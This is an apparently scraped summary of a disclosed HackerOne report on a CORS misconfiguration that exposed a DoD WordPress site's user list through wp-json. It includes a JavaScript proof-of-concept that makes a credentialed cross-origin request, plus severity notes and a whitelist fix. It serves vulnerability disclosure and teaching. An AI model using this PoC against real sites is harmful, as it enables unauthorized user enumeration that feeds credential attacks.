# HackerOne #1092125 - DoD: CORS misconfiguration -> sensitive exposure (WordPress wp-json)
Source: https://hackerone.com/reports/1092125
Reporter: whoisbinit (Binit Ghimire) | Disclosed 2022-04-07 | Severity Medium
Scraped: 2026-11-29

## Bug
A DoD WordPress site had a CORS misconfiguration on its REST API (`/wp-json/wp/v2/users/`) that
allowed ANY third-party origin to fetch the response. The endpoint exposes registered users' IDs,
names, and login usernames.

## PoC (origin reflection -> credentialed read)
```html
<script>
function exploitCORS(){
  var req=new XMLHttpRequest();
  req.open('get','https://TARGET/wp-json/wp/v2/users/',true);
  req.withCredentials=true;
  req.onload=()=>document.getElementById("fetchedResource").value=req.responseText;
  req.send();
}
</script>
```
Any site can read the user list cross-origin (two-way interaction with the domain), leaking the
WordPress user enumeration (IDs/usernames) that feeds credential attacks.

## Pattern / lesson
- WordPress `wp-json/wp/v2/users` is a classic CORS + info-disclosure combo: even "public by default"
  data becomes a finding when CORS lets arbitrary origins read it in-session (and user enumeration is
  a real pre-attack primitive).
- Severity Medium here because the data is low-sensitivity; the same misconfig on an authenticated,
  PII/token-bearing endpoint would be High/Critical (see Kettle API-key theft, Hostinger ATO).
- Fix (reporter's): maintain a whitelist of trusted domains; do NOT use a wildcard or programmatically
  reflect the supplied origin.
```
